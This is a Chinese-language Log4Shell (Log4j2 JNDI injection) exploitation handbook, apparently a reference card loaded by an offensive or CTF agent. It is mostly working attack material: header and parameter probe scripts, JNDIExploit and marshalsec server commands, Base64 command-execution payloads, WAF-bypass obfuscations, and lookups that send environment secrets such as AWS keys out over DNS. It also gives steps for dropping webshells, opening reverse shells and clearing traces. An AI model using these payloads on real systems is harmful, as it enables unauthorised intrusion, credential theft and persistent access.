---
title: Log4Shell（Log4j2 JNDI 注入）实战手册
categories: ["web"]
topics: ["Log4j2 lookup 注入", "JNDI/LDAP 回连", "本地工厂利用", "混淆绕过与无回显外带"]
signals: ["${jndi:ldap://", "log4j-core", "lookup", "javaSerializedData", "oast"]
load_when: "目标为 Java/Spring Boot 应用且请求头、参数或日志内容疑似被 Log4j2 记录，需要验证 ${jndi:...} 触发并构造利用链时"
---

# Log4Shell（Log4j2 JNDI 注入）实战手册

> **适用版本**：Log4j2 `2.0-beta9` 至 `2.14.1` 的 `log4j-core` 在启用 message lookup 时可通过 JNDI 触发远程类加载；`2.15.0` 收紧 JNDI 协议并默认禁止 LDAP 远程 codebase，`2.16.0` 移除 message lookup 并默认关闭 JNDI，`2.17.x` 继续修复 DoS 与 JDBC Appender 相关问题。JDK 侧：`6u141`/`7u131`/`8u121` 起 RMI/CORBA 远程 codebase 默认关闭，`8u191` 起 LDAP 的 `com.sun.jndi.ldap.object.trustURLCodebase` 默认 false，远程类加载路线随之失效。
> **最后更新**：2026-12-05
> **覆盖**：触发点枚举、lookup 语法、JNDI/LDAP 回连链路、本地工厂与反序列化载荷、混淆绕过、无回显外带、CTF 出题视角
> **参考**：Apache Log4j 安全公告、NVD、LunaSec、Cloudflare、Veracode（详见文末）

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：响应头出现 `Server: Apache-Coyote`、Spring Boot 默认错误页、`X-Application-Context`，或 `/actuator/env` 可读——说明目标是 Java 生态；此时任何会被写进日志的可控字符串（User-Agent、`X-Forwarded-For`、搜索关键字、JSON 字段、上传文件名）都是候选注入点。先拿到一条 DNS 回连记录，再谈利用。

5 分钟命令清单（先验证存在性，不做破坏性利用）：

```bash
TARGET=https://target.example.com
OAST=xxxx.oast.pro          # 换成自己的 DNS/HTTP 回连域名
ID=$(date +%s)

# 1. 看技术栈与是否 Java
curl -sI "$TARGET/" | grep -iE 'server|x-powered-by|x-application-context|set-cookie'
curl -s "$TARGET/actuator" | head -20

# 2. 单点探针：UA 注入（${...} 在双引号内要转义 $）
curl -s -o /dev/null "$TARGET/" -H "User-Agent: \${jndi:ldap://${ID}.${OAST}/a}"

# 3. header 全覆盖（很多应用只记录部分头）
for h in X-Forwarded-For X-Real-IP X-Api-Version X-Client-IP Referer Origin \
         Accept-Language Cookie X-Forwarded-Host Authorization; do
  curl -s -o /dev/null "$TARGET/" -H "$h: \${jndi:ldap://${ID}-$(echo "$h" | tr -cd 'a-zA-Z').${OAST}/a}"
done

# 4. 参数与 JSON 字段（登录、搜索、导出、评论）
curl -s -o /dev/null "$TARGET/api/login" -H 'Content-Type: application/json' \
  -d '{"username":"${jndi:ldap://'p-${ID}'.'${OAST}'/a}","password":"x"}'

# 5. 观察回连平台：有 DNS 记录 = lookup 被求值；有 LDAP/TCP 连接 = JNDI 走出去
```

| 现象 | 推断 |
| --- | --- |
| 回连平台只收到 DNS 查询，无 1389 端口连接 | `${jndi:...}` 已求值但 JNDI 客户端连接失败，可能出网被限制或端口不符 |
| 回连平台收到 LDAP 连接后立刻断开 | JNDI 已走到 LDAP，通常说明可继续投放载荷 |
| 页面报 500 且堆栈含 `javax.naming.CommunicationException` | JNDI lookup 真实执行，错误来自连不上攻击机 |
| 500 堆栈含 `JndiLookup` / `StrSubstitutor` | `log4j-core` 在 classpath 且 lookup 未关闭 |
| `${...}` 被原样回显但无回连 | 只是普通字符串回显，不代表存在漏洞 |
| `/actuator/env` 可读且含 `logging.config` | 可据此判断日志实现与配置文件位置 |
| 目标为 Spring Boot 内嵌 Tomcat | 本地工厂路线（`BeanFactory`）成功率高 |
| 上传文件名/日志导入功能被记录 | 存在二次触发点：文件写入后异步解析日志时再次 lookup |

## 核心知识点

### lookup 语法与触发面

Log4j2 用 `StrSubstitutor` 解析 `${prefix:name}`，`prefix` 大小写不敏感。默认可用 lookup 包括 `date`、`env`、`sys`、`java`、`lower`、`upper`、`main`、`jndi`、`log4j2` 等。`jndi` 与 `env`/`sys` 可嵌套，内层先求值，这既是外带手段也是 WAF 绕过手段。

典型 payload：

```text
${jndi:ldap://10.10.14.7:1389/Basic/Command/Base64/aWQ=}
${jndi:rmi://10.10.14.7:1099/Exploit}
${jndi:dns://10.10.14.7/anything}
```

触发面（按命中率排序）：请求头（尤其 `User-Agent`、`X-Forwarded-For`、`X-Api-Version`）→ 查询参数 → JSON/XML 请求体字段 → 表单字段 → Cookie → URL path → 上传文件名 → MQ 消息体 → 第三方回调内容。凡是“以后要写日志”的字符串，都值得打一枪。

### JNDI 到 LDAP/RMI 的回连链路

`jndi` lookup 会把 URL 交给 `InitialContext.lookup()`。LDAP 服务端可在条目里返回三种属性，客户端 `com.sun.jndi.ldap.Obj` 解析后会走不同分支：

| 返回属性 | 客户端行为 | 生效条件 |
| --- | --- | --- |
| `javaCodebase` + `javaFactory` + `javaClassName` | 从 codebase 下载 class 并加载 | JDK 8u191 以下（LDAP `trustURLCodebase=true`） |
| `javaSerializedData` | 直接反序列化字节流 | 目标 classpath 有可用 gadget |
| `javaClassName` + `javaFactory` 指向本地工厂类 | 反射实例化本地类并调用 setter | classpath 里有该工厂类（如 Tomcat） |

RMI 与 LDAP 的差别：RMI 直接返回 `Remote` 引用对象，走 `Reference`/`RemoteReference` 的 codebase 路径，受 `com.sun.jndi.rmi.object.trustURLCodebase` 控制；LDAP 更灵活，能返回属性、序列化数据，因此是 Log4Shell 的主路线。

### LDAP 返回序列化数据（javaSerializedData）

把 ysoserial 生成的 gadget 序列化字节作为 `javaSerializedData` 属性值返回，客户端 `Obj.decodeObject()` 会调用 `deserializeObject`，等于在目标进程里触发一次 Java 原生反序列化。条件是目标 classpath 存在 gadget 依赖（`commons-collections`、`commons-beanutils`、`groovy`、`xstream` 等），与 JDK 版本的关系只是不再需要远程下载 class。

注意：`javaSerializedData` 的解析发生在 JNDI 客户端，仍然受 `com.sun.jndi.ldap.object.trustSerialData`（较新 JDK 引入）限制；实测优先用本地工厂路线，失败再换序列化路线。

### 本地工厂：没有远程 codebase 也能打

`trustURLCodebase=false` 之后，JNDI 仍允许 `javaFactory` 指向 classpath 上的已有类，由 `NamingManager.getObjectInstance` 反射实例化。经典组合是 Tomcat 的 `org.apache.naming.factory.BeanFactory`：

- `javaClassName=org.apache.naming.factory.BeanFactory`（本地类，一定存在）
- `javaFactory=org.apache.naming.factory.BeanFactory`
- 额外属性 `forceString=x=eval`，让 BeanFactory 调用目标对象的 `eval` 方法
- 目标对象由 `javaClassName` 指向需要无参构造的类，如 `javax.el.ELProcessor`（Tomcat 自带 EL 实现），其属性 `x` 被赋值为 EL 表达式 `${...}`，`eval` 执行

同理可换 `groovy.lang.GroovyShell`（`evaluate`）、`org.yaml.snakeyaml.Yaml`（依赖具体调用方式）等，视 classpath 而定。Spring Boot 内嵌 Tomcat 时该路线命中率高，因为 `tomcat-catalina` 与 EL 实现都在。

### 无回显外带与环境探测

内层 lookup 可以把环境信息拼进域名，形成 OOB 外带：

```text
${jndi:ldap://${env:USER}.${ID}.oast.pro/a}
${jndi:ldap://${sys:user.dir}.oast.pro/a}
${jndi:ldap://${java:version}.oast.pro/a}
${jndi:ldap://${env:AWS_ACCESS_KEY_ID}.oast.pro/a}
```

限制：DNS 标签最长 63 字节、总长 253 字节，值里含空格/斜杠会直接失败，需要对值做 base32/base64url 再拼，或只取前缀。`${java:version}`、`${java:os}`、`${env:JAVA_HOME}` 是最稳的探测字段。

### 版本差异与利用面判定

- `2.15.0`：限制 JNDI 协议、默认不允许 LDAP 远程类加载，但 lookups 仍在，本地工厂路线可能仍通。
- `2.16.0`：移除 message lookup，`${jndi:...}` 不再被解析，基本只能转向其他注入面。
- `2.17.x`：修 DoS 与 JDBC Appender 配置注入；message lookup 仍关闭。
- 判定手段：`${java:version}` 回连、`/actuator/env`、错误页堆栈里的 `log4j-core-x.y.z.jar`、`/actuator/heapdump` 搜 `log4j`、`/actuator/info` 的自定义字段。

## 攻击链与解题流程

### Step 1 确认触发点

**目的**：确定哪个输入会被日志系统解析，且能稳定回连。
**命令**：Triage 阶段的 header/参数循环；同一 payload 至少打 3 个位置。
**前提**：目标出网到攻击机（或 DNS 可达）。
**失败分支**：全部无回连 → 换协议（`dns`/`rmi`）、换内层编码（`${lower:}`）、检查是否被 WAF 拦截后返回 403；也可能是日志异步批量落盘，延迟数分钟才出现，需等待。

### Step 2 搭 JNDI 服务

**目的**：让 LDAP 回包携带可利用属性。
**命令**：

```bash
# 一键版：LDAP + 本地工厂 + Base64 命令
java -jar JNDIExploit-1.4-SNAPSHOT.jar -i 10.10.14.7 -p 8888

# 或 marshalsec + 自建 HTTP 托管恶意 class
java -cp marshalsec-0.0.3-SNAPSHOT-all.jar marshalsec.jndi.LDAPRefServer \
     "http://10.10.14.7:8000/#Exploit" 1389
```

**前提**：JDK 8 可运行工具；攻击机 1389/1099/8888 端口对目标可达。
**失败分支**：收到连接但立即断开 → 属性格式错误或 `javaClassName` 不匹配；目标 JDK 高且无可用本地工厂 → 改走 `javaSerializedData`。

### Step 3 判定可用路线

**目的**：区分“远程 codebase 可用 / 只能本地工厂 / 只能反序列化”。
**命令**：先发 `${jndi:ldap://ip:1389/a}`，看服务端日志里客户端请求的条目；再依次试 `Basic/TomcatBypass/Command/Base64/<b64>`、纯 `javaSerializedData`。
**前提**：已确认 LDAP 可达。
**失败分支**：TomcatBypass 报 `ClassNotFoundException` → classpath 无 `BeanFactory` 或 EL 实现；序列化路线报 `ClassNotFoundException` → 换 gadget（CommonsBeanutils、Groovy、XStream）。

### Step 4 构造命令执行与回显

**目的**：拿到可读输出或稳定 shell。
**命令**：

```bash
CMD=$(printf 'id' | base64 -w0)
curl -s -G 'http://target/api/search' \
  --data-urlencode 'q=${jndi:ldap://10.10.14.7:8888/Basic/Command/Base64/'"$CMD"'}'
```

**前提**：Step 3 已确认路线。
**失败分支**：命令执行但无回显 → 改用 OOB（`curl http://oast/$(id|base64)`）、写文件到 webroot、或上内存马；若 `Runtime.exec` 被安全管理器拦截，试反射调用 `ProcessBuilder` 或换 `ScriptEngine`。

### Step 5 外带数据与收尾

**目的**：在无回显环境下取信息、留后门、清理痕迹。
**命令**：用 `${jndi:dns://...}` 做分块外带；用写文件 payload 落地 webshell；用 `JNDIExploit` 的 `ReverseShell` 模板拿交互 shell。
**前提**：出网策略允许。
**失败分支**：仅 DNS 出网 → 用 DNS 隧道分块传输；完全不出网 → 只能盲打本地工厂 + 写文件，需结合文件读取漏洞验证。

## 常见变体与绕过

WAF 通常只匹配字面量 `${jndi:` 或 `ldap://`，Log4j 的嵌套求值给了大量等价写法：

```text
${${lower:j}ndi:ldap://x/a}
${${upper:j}ndi:ldap://x/a}
${${::-j}${::-n}${::-d}${::-i}:ldap://x/a}
${${env:BARFOO:-j}ndi:ldap://x/a}
${jndi:${lower:l}${lower:d}a${lower:p}://x/a}
${jn${lower:d}i:ldap://x/a}
${JNDI:LDAP://x/a}
${jndi:ldap://127.0.0.1:1389/a}       # 借目标本机代理/SSRF
```

其他变体：

- **跨 header 分片**：`X-Forwarded-For: ${jndi:` 与 `X-Client-IP: ldap://x/a}` 若被拼进同一行日志，可绕单字段关键字检测。
- **Unicode 转义**：部分日志框架/中间件会先做 `\u006a` 解码，可写成 `\u0024\u007b...`。
- **双重编码**：参数先 URL 编码一次，服务端解码后再进日志。
- **协议替换**：`dns`、`rmi`、`iiop`、`ldaps`、`nis`，取决于目标出网策略与 JDK 支持。
- **大小写混合**：`${JnDi:...}` 对 Log4j 合法，对正则不友好。
- **payload 位置替换**：把 payload 放进 multipart 文件名、XML CDATA、JWT 声明、GraphQL 变量，只要最终进日志。

## 工具与脚本模板

### 依赖与版本

| 组件 | 版本/前提 | 说明 |
| --- | --- | --- |
| OpenJDK | 8u191 以下（理想） | 远程 codebase 仍可用；高版本只走本地工厂/序列化 |
| JNDIExploit | `1.4-SNAPSHOT`，JDK 8 | LDAP/RMI 一体化，内置 `TomcatBypass`、`Base64` 命令模板 |
| marshalsec | `0.0.3-SNAPSHOT` | 起 LDAP/RMI referral，需另起 HTTP 托管 class |
| ysoserial | JDK 8 | 生成 `CommonsBeanutils1`、`CommonsCollections*` 等 |
| log4j-scan | Python3 + requests | 批量 DNS 回连探测，适合资产测绘 |
| oast/dnslog 平台 | 公网可达 | 验证出网、做无回显外带 |

模板一：批量 header 探测（保存为 `probe.sh`）

```bash
#!/usr/bin/env bash
# 用法: ./probe.sh https://target.example.com  xxxx.oast.pro
set -u
T="$1"; O="$2"; ID=$(date +%s)
probe() {
  local h="$1"
  curl -s -o /dev/null -m 6 "$T" \
    -H "$h: \${jndi:ldap://${ID}-$(echo -n "$h" | tr -cd 'a-zA-Z').${O}/a}"
}
for h in User-Agent X-Forwarded-For X-Real-IP X-Api-Version X-Client-IP \
         Referer Origin Accept-Language X-Forwarded-Host; do
  probe "$h"
done
echo "去 ${O} 查看 ${ID}-* 的回连记录"
```

模板二：命令注入到参数并触发

```bash
CMD=$(printf 'id' | base64 -w0)
PAYLOAD='${jndi:ldap://10.10.14.7:8888/Basic/Command/Base64/'"$CMD"'}'
curl -s -G 'http://target/api/search' --data-urlencode "q=$PAYLOAD"
# 若目标是 JSON 接口
curl -s 'http://target/api/login' -H 'Content-Type: application/json' \
  -d "{\"username\":\"$PAYLOAD\",\"password\":\"x\"}"
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| `${...}` 被当前 shell 展开 | 命令里看到空串或 `bad substitution` | 单引号包裹，或用 `\${` 转义 |
| 回连平台只看 HTTP 不看 DNS | 误判“无漏洞” | 平台需同时开 DNS 与 LDAP/TCP 监听 |
| 目标不出网就判死 | 内网目标其实可访问内网 JNDI 服务 | 用目标同网段机器起 LDAP，或试 `ldap://127.0.0.1` |
| 只看 UA 一条 header | 漏掉真正被记录的头 | 按列表逐个打，带唯一 ID |
| 认为 2.15.0 一定安全 | 实际本地工厂仍可打 | 用 `TomcatBypass` 模板实测 |
| 忽略日志异步 | 当场无回连就放弃 | 等 1–5 分钟再刷平台，或触发日志 flush |
| 把 `${jndi:ldap://}` 原样放进 URL 未编码 | 服务端解析成畸形 URL | `--data-urlencode` 或 `%24%7B...` 编码 |

## 进阶方向

- **二次触发**：日志落盘后被 ELK/Logstash、SIEM 或应用自身再次解析，形成“存储型 Log4Shell”；CTF 里常见于“日志查看”功能。
- **JDBC Appender 配置注入**：在能写日志配置的前提下，通过 `JDBCAppender` 的 `connectionSource` 触发 JNDI（`2.17.1` 之前）。
- **Log4j 1.x**：`JMSAppender`、`SocketAppender`、`JMSSink` 的 `TopicBindingName`/`TopicConnectionFactoryBindingName` 是另一条 JNDI 路线。
- **内存马**：通过反序列化注入 Filter/Servlet/Listener，规避文件落地检测。
- **检测与加固**：`log4j2.formatMsgNoLookups=true`、移除 `JndiLookup` 类、升级到 `2.17.1+`；WAF 规则关注 `${`、`jndi:`、`ldap://` 与出网 1389 端口的组合。
- **CTF 出题视角**：黑名单过滤 `jndi` 但漏掉 `${lower:}` 嵌套；只过滤 UA 但记录 `X-Api-Version`；出网只放行 DNS 逼你用外带。

## 参考来源

1. Apache Log4j Security Vulnerabilities — https://logging.apache.org/log4j/2.x/security.html（访问于 2026-12-05）
2. NVD CVE-2021-44228 — https://nvd.nist.gov/vuln/detail/CVE-2021-44228（访问于 2026-12-05）
3. LunaSec: Log4Shell 漏洞分析 — https://www.lunasec.io/docs/blog/log4j-zero-day/（访问于 2026-12-05）
4. Cloudflare: Inside the Log4j2 vulnerability — https://blog.cloudflare.com/inside-the-log4j2-vulnerability-cve-2021-44228/（访问于 2026-12-05）
5. Veracode: Exploiting JNDI Injections in Java — https://www.veracode.com/blog/research/exploiting-jndi-injections-java（访问于 2026-12-05）
6. JNDIExploit — https://github.com/feihong-cs/JNDIExploit（访问于 2026-12-05）
7. marshalsec — https://github.com/mbechler/marshalsec（访问于 2026-12-05）
8. ysoserial — https://github.com/frohoff/ysoserial（访问于 2026-12-05）
9. log4j-scan — https://github.com/fullhunt/log4j-scan（访问于 2026-12-05）
